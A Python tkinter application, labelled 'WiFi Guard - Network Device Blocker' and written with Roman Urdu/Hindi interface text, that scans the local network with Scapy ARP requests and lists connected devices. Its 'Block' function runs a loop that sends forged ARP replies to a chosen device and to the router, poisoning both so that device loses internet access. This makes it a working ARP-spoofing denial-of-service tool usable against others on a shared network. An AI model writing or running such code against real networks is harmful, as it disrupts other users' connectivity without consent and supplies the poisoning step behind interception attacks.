import os
import sys
import time
import socket
import threading
import subprocess
import tkinter as tk
from tkinter import ttk, messagebox

try:
    from scapy.all import ARP, Ether, srp, sendp, conf
    SCAPY_OK = True
except ImportError:
    SCAPY_OK = False

class WiFiGuardApp:
    def __init__(self, root):
        self.root = root
        self.root.title("WiFi Guard - Network Device Blocker")
        self.root.geometry("620x450")
        self.root.resizable(False, False)

        self.blocked_devices = {} # {ip: (mac, stop_event)}
        self.gateway_ip = self.get_gateway_ip()
        self.gateway_mac = None

        # Header Info
        top_frame = tk.Frame(root, bg="#1e293b", pady=10)
        top_frame.pack(fill="x")
        tk.Label(top_frame, text="WiFi Guard - Connected Devices Controller", fg="#38bdf8", bg="#1e293b", font=("Arial", 12, "bold")).pack()
        self.info_label = tk.Label(top_frame, text=f"Router (Gateway) IP: {self.gateway_ip or 'Not Found'}", fg="#cbd5e1", bg="#1e293b", font=("Arial", 9))
        self.info_label.pack()

        # Buttons Frame
        btn_frame = tk.Frame(root, pady=8)
        btn_frame.pack(fill="x", padx=15)
        self.btn_scan = tk.Button(btn_frame, text="Scan WiFi Devices", bg="#0284c7", fg="white", font=("Arial", 9, "bold"), padx=12, command=self.start_scan)
        self.btn_scan.pack(side="left")

        self.btn_block = tk.Button(btn_frame, text="Block Selected Device", bg="#dc2626", fg="white", font=("Arial", 9, "bold"), padx=12, command=self.block_selected)
        self.btn_block.pack(side="left", padx=10)

        self.btn_unblock = tk.Button(btn_frame, text="Unblock Selected", bg="#16a34a", fg="white", font=("Arial", 9, "bold"), padx=12, command=self.unblock_selected)
        self.btn_unblock.pack(side="left")

        # Device Table
        cols = ("IP Address", "MAC Address", "Device / Hostname", "Status")
        self.tree = ttk.Treeview(root, columns=cols, show="headings", height=13)
        for col in cols:
            self.tree.heading(col, text=col)
        self.tree.column("IP Address", width=130)
        self.tree.column("MAC Address", width=150)
        self.tree.column("Device / Hostname", width=190)
        self.tree.column("Status", width=110)
        self.tree.pack(padx=15, pady=5, fill="both")

        # Status Bar
        self.status_label = tk.Label(root, text="Ready (Run as Administrator & ensure Npcap is installed)", fg="blue", font=("Arial", 9))
        self.status_label.pack(pady=5)

        if not SCAPY_OK:
            messagebox.showwarning("Driver Missing", "Scapy/Npcap load nahi hua! Block karne ke liye Npcap install karein.")

    def get_gateway_ip(self):
        try:
            out = subprocess.check_output("ipconfig", shell=True).decode(errors="ignore")
            for line in out.splitlines():
                if "Default Gateway" in line and ":" in line:
                    gw = line.split(":")[-1].strip()
                    if gw and "." in gw:
                        return gw
        except Exception:
            pass
        return None

    def start_scan(self):
        if not self.gateway_ip:
            self.gateway_ip = self.get_gateway_ip()
        if not self.gateway_ip:
            messagebox.showerror("Error", "Wi-Fi Router (Gateway) nahi mila! Check karein ke Wi-Fi connected hai.")
            return
        self.btn_scan.config(state="disabled")
        self.status_label.config(text="Wi-Fi par jude tamam devices scan ho rahe hain...", fg="orange")
        threading.Thread(target=self.scan_network, daemon=True).start()

    def scan_network(self):
        try:
            subnet = ".".join(self.gateway_ip.split(".")[:3]) + ".1/24"
            for item in self.tree.get_children():
                self.tree.delete(item)

            if SCAPY_OK:
                ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=subnet), timeout=2, verbose=0)
                for _, rcv in ans:
                    ip = rcv.psrc
                    mac = rcv.hwsrc.upper()
                    if ip == self.gateway_ip:
                        self.gateway_mac = mac
                        name = "Wi-Fi Router (Gateway)"
                        status = "Router"
                    else:
                        try:
                            name = socket.gethostbyaddr(ip)[0]
                        except Exception:
                            name = "Unknown Device"
                        status = "BLOCKED" if ip in self.blocked_devices else "Active"
                    self.tree.insert("", "end", values=(ip, mac, name, status))
            self.status_label.config(text="Scan Mukammal! Kisi bhi device ko select karke Block dabaein.", fg="green")
        except Exception as e:
            self.status_label.config(text=f"Error: {str(e)}", fg="red")
        finally:
            self.btn_scan.config(state="normal")

    def arp_cut_worker(self, target_ip, target_mac, stop_event):
        # Target device aur Router dono ko galat MAC bhej kar internet cut karna
        pkt_to_target = Ether(dst=target_mac)/ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=self.gateway_ip)
        pkt_to_gateway = Ether(dst=self.gateway_mac)/ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac, psrc=target_ip) if self.gateway_mac else None
        while not stop_event.is_set():
            try:
                sendp(pkt_to_target, verbose=0)
                if pkt_to_gateway:
                    sendp(pkt_to_gateway, verbose=0)
            except Exception:
                pass
            time.sleep(1.5)

    def block_selected(self):
        selected = self.tree.selection()
        if not selected:
            messagebox.showinfo("Select Device", "Pehle list mein se kisi device par click karein!")
            return
        vals = self.tree.item(selected[0], "values")
        ip, mac, name, _ = vals
        if ip == self.gateway_ip:
            messagebox.showerror("Error", "Aap apne Router ko block nahi kar sakte!")
            return
        if ip in self.blocked_devices:
            return

        stop_event = threading.Event()
        self.blocked_devices[ip] = (mac, stop_event)
        threading.Thread(target=self.arp_cut_worker, args=(ip, mac, stop_event), daemon=True).start()
        self.tree.item(selected[0], values=(ip, mac, name, "BLOCKED"))
        self.status_label.config(text=f"{ip} ({name}) ka internet block kar diya gaya hai!", fg="red")

    def unblock_selected(self):
        selected = self.tree.selection()
        if not selected:
            return
        vals = self.tree.item(selected[0], "values")
        ip, mac, name, _ = vals
        if ip in self.blocked_devices:
            _, stop_event = self.blocked_devices.pop(ip)
            stop_event.set()
            self.tree.item(selected[0], values=(ip, mac, name, "Active"))
            self.status_label.config(text=f"{ip} ko unblock kar diya gaya hai.", fg="green")

    def on_close(self):
        for _, (_, stop_event) in self.blocked_devices.items():
            stop_event.set()
        self.root.destroy()

if __name__ == "__main__":
    root = tk.Tk()
    app = WiFiGuardApp(root)
    root.protocol("WM_DELETE_WINDOW", app.on_close)
    root.mainloop()
